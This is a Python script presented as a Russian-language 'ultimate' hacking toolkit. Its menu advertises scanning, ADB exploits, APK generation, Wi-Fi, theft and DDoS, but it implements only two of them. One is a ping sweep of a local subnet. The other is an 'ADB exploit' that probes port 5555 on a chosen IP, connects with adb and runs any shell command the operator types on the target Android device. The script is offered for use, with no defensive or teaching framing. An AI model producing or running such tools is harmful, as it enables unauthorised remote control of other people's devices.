#!/usr/bin/env python3
import os, sys, subprocess, time, threading, socket

class Colors: RED,GREEN,YELLOW,BLUE,PURPLE,CYAN,RESET,BOLD = '\033[91m','\033[92m','\033[93m','\033[94m','\033[95m','\033[96m','\033[0m','\033[1m'

def clear(): os.system('clear')
def show_banner():
    print(f"""{Colors.RED}{Colors.BOLD}
╔══════════════════════════════════════════════════════════════════════════╗
║    ██╗    ██╗ █████╗ ██╗  ██╗██╗      ██╗  ██╗                          ║
║    ██║    ██║██╔══██╗██║ ██╔╝██║      ╚██╗██╔╝                          ║
║    ██║ █╗ ██║███████║█████╔╝ ██║       ╚███╔╝                           ║
║    ██║███╗██║██╔══██║██╔═██╗ ██║       ██╔██╗                           ║
║    ╚███╔███╔╝██║  ██║██║  ██╗███████╗██╔╝ ██╗                          ║
║     ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝                          ║
║                   ╔══════════════════════════════════╗                  ║
║                   ║  {Colors.YELLOW}[ УЛЬТИМАТИВНЫЙ ИНСТРУМЕНТ ]{Colors.RED}   ║                  ║
║                   ║  {Colors.GREEN}[ ВЕРСИЯ 3.0.0 | PRO EDITION ]{Colors.RED}  ║                  ║
║                   ╚══════════════════════════════════╝                  ║
║  {Colors.YELLOW}[1] Сканер сети{Colors.RED}  {Colors.YELLOW}[2] ADB эксплойты{Colors.RED}  {Colors.YELLOW}[3] APK ген{Colors.RED}  {Colors.YELLOW}[4] Wi-Fi{Colors.RED}  {Colors.YELLOW}[5] Кража{Colors.RED}  {Colors.YELLOW}[6] DDoS{Colors.RED}  {Colors.YELLOW}[0] Выход{Colors.RED} ║
╚══════════════════════════════════════════════════════════════════════════╝{Colors.RESET}""")

def scan():
    print(f"{Colors.GREEN}[+] Сканирование...{Colors.RESET}")
    subprocess.run(['ip', 'addr'])
    subnet = "192.168.1"
    for i in range(1,255):
        ip = f"{subnet}.{i}"
        r = subprocess.run(['ping','-c','1','-W','1',ip], capture_output=True)
        if r.returncode == 0: print(f"{Colors.RED}[+] {ip}{Colors.RESET}")

def adb_exploit():
    target = input(f"{Colors.YELLOW}IP: {Colors.RESET}")
    s = socket.socket()
    s.settimeout(2)
    if s.connect_ex((target,5555)) == 0:
        print(f"{Colors.RED}[+] Уязвим!{Colors.RESET}")
        subprocess.run(['adb','connect',f'{target}:5555'])
        cmd = input("Shell команда: ")
        subprocess.run(['adb','-s',target,'shell',cmd])
    else: print(f"{Colors.RED}[-] Не уязвим{Colors.RESET}")

def main():
    while True:
        clear(); show_banner()
        c = input(f"{Colors.RED}> {Colors.RESET}")
        if c == '1': scan()
        elif c == '2': adb_exploit()
        elif c == '0': sys.exit(0)
        input("\n[Enter]")

if __name__ == "__main__": main()
